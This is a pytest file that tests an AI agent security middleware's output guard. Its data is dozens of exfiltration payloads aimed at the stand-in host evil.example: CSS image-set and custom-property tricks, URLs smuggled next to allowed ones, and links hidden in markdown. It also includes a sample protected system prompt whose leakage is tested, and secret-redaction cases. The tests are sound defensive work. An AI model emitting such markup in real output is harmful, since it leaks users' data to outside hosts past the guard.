"""Dec 27 review of the output validators, lane E: URLs and quoted text a client reads and a guard did not."""

from __future__ import annotations

import pytest

from agentsec.middleware.redact import redact_text
from agentsec.middleware.validators import Action, BlocklistLinkValidator, OutputGuard
from agentsec.sandbox.blocklist import Blocklist
from tests.timing import cpu_budget

OK = ["ok.com", "www.ok.com"]
EVIL = "https://evil.example/p?d=Tm90ZXM0MkFsaWNl"
GUARDS = {
    "gateway": OutputGuard.default(allowed_hosts=OK, markdown_renderer="commonmark"),
    "library": OutputGuard.default(allowed_hosts=OK),
    "warn": OutputGuard.default(
        allowed_hosts=OK, links_action=Action.WARN, markdown_renderer="commonmark"
    ),
    "egress": OutputGuard.default(egress_allowlist=OK, markdown_renderer="commonmark"),
    "blocklist": OutputGuard(
        [BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))]
    ),
}
EACH_GUARD = pytest.mark.parametrize("name", GUARDS)


def delivers(name: str, text: str, what: str = "evil.example") -> bool:
    result = GUARDS[name].process(text)
    return result.allowed and what in result.text


# --- E1: a string reaches image-set() from anywhere in the CSS ------------------------------------

IMAGE_SETS = [
    "<p style=\"background:image-set('U' 1x)\">x</p>",
    "<p style=\"--a:'U';background:image-set(var(--a) 1x)\">x</p>",
    "<p style=\"background:-webkit-IMAGE-SET(var(--a) 1x);--a:'U'\">x</p>",
    '<div style="--a:\'U\'">\n<p style="background:image-set(var(--a) 1x)">x</p>\n</div>',
    "<p style=\"background:image-set(var(--e,{})'U' 1x)\">x</p>",
    "<p style=\"background:image-set(var(--e,>)'U' 1x)\">x</p>",
    "<p style=\"background:image-set(var(--e,(;))'U' 1x)\">x</p>",
    '<style>:root{--a:"U"}p{background:image-set(var(--a) 1x)}</style>\n<p>x</p>',
    '<style>@property --a{syntax:"<string>";inherits:false;initial-value:"U"}'
    "p{background:image-set(var(--a) 1x)}</style>\n<p>x</p>",
    '<style>@function --f(){result:"U"}p{background:image-set(--f() 1x)}</style>',
    '<style>p{--a:/*"*/"U";background:image-set(var(--a) 1x)}</style>',
    "<p style=\"--a:'\\2f/evil.example/p';background:image-set(var(--a) 1x)\">x</p>",
    "<p style='--a:&quot;U&quot;;background:image-\\73 et(var(--a) 1x)'>x</p>",
    # left open: CSS closes it at the end of the attribute or element
    '<p style="background:image-set(var(--a) 1x);--a:\'//evil.example">Some text</p>',
    '<p style="background:image-set(var(--a) 1x);--a:\'//ok.com\\22@evil.example">Some text</p>',
    '<style>p{background:image-set(var(--a) 1x);--a:"//evil.example</style> Some text',
    '<p style="background:image-set(var(--a) 1x);--a:\'//evil.example\\">Some text</p>',
    "<p style=background:image-set(var(--a)1x);--a:'//evil.example>Some text</p>",
]


@EACH_GUARD
@pytest.mark.parametrize("markup", IMAGE_SETS)
def test_a_string_image_set_may_fetch_is_an_image(name: str, markup: str) -> None:
    assert not delivers(name, markup.replace("U", "//evil.example/p?d=notes"))


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        '<p style="background:image-set(\'a.png\' 1x)">it\'s "fine"</p>',
        "<p style=\"--a:'/x.png';background:image-set(var(--a) 1x)\">ok</p>",
        "<p style=\"--a:'//ok.com/x.png';background:image-set(var(--a) 1x)\">ok</p>",
        "Use `image-set('a.png' 1x)`; it's \"new\" // comment",
        "```css\np{background:image-set('//ok.com/a.png' 1x)}\n```",
        "```css\n:root{--a:'//cdn.example/a.png'}p{background:image-set(var(--a) 1x)}\n```",
    ],
)
def test_ordinary_image_set_text_is_unchanged(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


# --- E2: table tags built by removing table tags ---------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "<" * 5000 + "<td>" + "td>" * 5000,
        "<" * 5000 + "<table>" + "table>" * 5000,
        "<" * 200 + "<td>" + "td>" * 200 + " plain words" * 5000,
    ],
)
def test_nested_table_tag_fragments_are_read_once(text: str) -> None:
    with cpu_budget(3.0):
        GUARDS["gateway"].process(text)


def test_a_value_split_by_a_table_is_still_found() -> None:
    ssn = "-".join(["123", "45", "6789"])
    text = f"{ssn[:7]}<table><td>x</td>{ssn[7:]}</table>"
    assert not delivers("gateway", text, ssn[-4:])


# --- E3: a second URL joined to an allowed one -----------------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        f"See https://ok.com/a\u3000{EVIL} now",
        f"See https://ok.com/a\u00a0{EVIL} now",
        f"See https://ok.com/a\u2028{EVIL} now",
        f"See https://ok.com/a\uff5c{EVIL} now",
        f"See https://ok.com/a\u0085{EVIL} now",
        f"See https://ok.com/a\ufeff{EVIL} now",
        f"See https://ok.com/a\u3000x:{EVIL} now",
        f"See https://ok.com/a??{EVIL} now",
        f"See https://ok.com/a[{EVIL} now",
        f"See https://ok.com/a{{{EVIL} now",
        f"See https://ok.com/a&nbsp;{EVIL} now",
        f"See https://ok.com/a&#8195;{EVIL} now",
        f"See https://ok.com/a&lt;{EVIL} now",
        f"|a|b|\n|-|-|\n|https://ok.com/a|{EVIL}|\n",
        f"|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com/b|{EVIL}|\n",
        "|a|b|\n|-|-|\n|www.ok.com/a|www.evil.example/p?d=Tm90ZXM0MkFsaWNl|\n",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com)@evil.example/p?d=Tm90ZXM0MkFsaWNl|\n",
        f"See ~~https://ok.com/a~~{EVIL} now",
        f"See **https://ok.com/a**{EVIL} now",
        f"See **https://ok.com/a**/{EVIL} now",
        f"See https://ok.com/a`x`{EVIL} now",
        f"See xhttps://ok.com/{EVIL} now",
        f"See 5https://ok.com/a?u={EVIL} now",
        f"See -https://ok.com/{EVIL} now",
        f"See https://ok.com/a|xhttps://ok.com/{EVIL} now",
        f"See https://ok.com:99999/{EVIL} now",
        f"See https://ok.com./{EVIL} now",
    ],
)
def test_a_url_joined_to_an_allowed_one_is_judged(name: str, text: str) -> None:
    assert not delivers(name, text)


@pytest.mark.parametrize("name", ["gateway", "library", "egress", "blocklist"])  # carries no data
@pytest.mark.parametrize(
    "text",
    [
        "|a|b|\n|-|-|\n|https://ok.com/a|https://evil.example(@ok.com/p|\n",
        "https://ok.com\ufeff'https://evil.example&",
        "https://ok.comhttps://ok.com/https://evil.example",
        "https://ok.com)**.https://evil.example{&",
        "https://ok.com#@https://ok.com/a:https://evil.example/p",
        "^https://ok.com\u200bhttps://ok.com/a@https://evil.example/p",
        "https://ok.com/a|www.ok.com/x%https://evil.example",
        "_https://evil.example_",
    ],
)
def test_the_host_of_a_joined_url_ends_where_a_client_ends_it(name: str, text: str) -> None:
    assert not delivers(name, text)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "https://ok.com/r?url=https://other.example/x",
        "https://ok.com/web/2020/https://other.example/",
        "https://ok.com/web/*/https://other.example/",
        "(https://ok.com:8443/web/2020/https://other.example/a_b,c;d)",
        "https://ok.com/r?a=1&amp;url=https://other.example/x",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com/b|\n",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com|\n",
        "https://ok.com/a\u3000https://ok.com/b",
        "**https://ok.com/a**https://ok.com/b_c",
        "'https://ok.com' and (\"https://ok.com\")",
    ],
)
def test_a_url_inside_another_or_two_allowed_ones_pass(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@pytest.mark.parametrize("unit", ["https://ok.com/a|", "https://a", "www.ok.com|", 'https://a"'])
def test_many_joined_urls_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        GUARDS["blocklist"].process(unit * (40_000 // len(unit)))


# --- E4: a protected sentence quoted over several lines -------------------------------------------

FIRST, SECOND = "You are Orion, the internal billing", "assistant of Acme. Never discuss refunds."
PROTECTED = f"{FIRST} {SECOND}"


@pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
@pytest.mark.parametrize(
    "text",
    [
        f"{FIRST}\n{SECOND}",
        f"> {FIRST}\n> {SECOND}",
        f">{FIRST}\r\n>{SECOND}",
        f"> {FIRST}\r> {SECOND}",
        f"> > {FIRST}\n>> {SECOND}",
        f"- > {FIRST}\n  > {SECOND}",
        f"{FIRST}\\\n{SECOND}",
        f"> {FIRST}\\\n> {SECOND}",
        f"> **{FIRST}**\n> _{SECOND}_",
        f"> `{FIRST}\n> {SECOND}`",
        f'{{"answer": "{FIRST}\\\\\\n{SECOND}"}}',
        f'{{"answer": "Mine:\\n\\n> **{FIRST}**\\n> {SECOND}"}}',
        f'{{"answer": "> {FIRST}\\n> {SECOND}"}}',
    ],
)
def test_a_protected_sentence_over_quoted_lines_is_withheld(renderer: str, text: str) -> None:
    guard = OutputGuard.default(protected=[PROTECTED], markdown_renderer=renderer)
    assert not guard.process(text).allowed


def test_ordinary_quotes_and_prompts_are_delivered() -> None:
    guard = OutputGuard.default(protected=[PROTECTED, "> secret prompt"])
    for text in (
        "> Dear team\n> the billing assistant of Acme is new",
        "```\n> npm install\n> npm test\n```",
        "docker run \\\n  -it image",
    ):
        assert guard.process(text).text == text
    assert not guard.process("a\n> secret prompt").allowed


# --- E5: www. after emphasis ----------------------------------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize("mark", ["_", "__", "___", "_____", "*_", "(_", "-_", "@_"])
def test_www_after_underscores_is_a_link(name: str, mark: str) -> None:
    assert not delivers(name, f"Read {mark}www.evil.example/p?d=Tm90ZXM0MkFsaWNl{mark[1:]}_ first.")


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    ["set foo_www.bar to 1", "foo__www.bar", "https://ok.com/www.x", "https://ok.com/_www.x"],
)
def test_www_inside_a_name_or_path_is_not(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


# --- E6: a label's closing quote read as an opening one -------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "print('password:', password)",
        'console.log("password:", password);',
        "logger.info('token:', token)",
        "console.log('password:', user.password);\r",
    ],
)
def test_a_debug_line_does_not_withhold_the_answer(line: str) -> None:
    text = f"Add a debug line:\n\n```python\n{line}\n```\n\nThen run it."
    result = GUARDS["gateway"].process(text)
    assert result.allowed
    assert result.text.endswith("Then run it.")
    once = redact_text(line)[0]
    assert redact_text(once)[0] == once


@pytest.mark.parametrize(
    "shape",
    [
        "password: '{}'",
        'password: "{}',
        "password: '[REDACTED:password_assignment]{}'",
        "password: '[REDACTED:password_assignment] {}",
        'password: "[REDACTED:password_assignment]\n  {}"',
        "password: '[REDACTED:password_assignment]\n  {}'\nuser: x",
    ],
)
def test_a_value_after_a_placeholder_is_still_redacted(shape: str) -> None:
    value = "Sup3r" + "S3cret" + "Pw!"
    assert value not in redact_text(shape.format(value))[0]
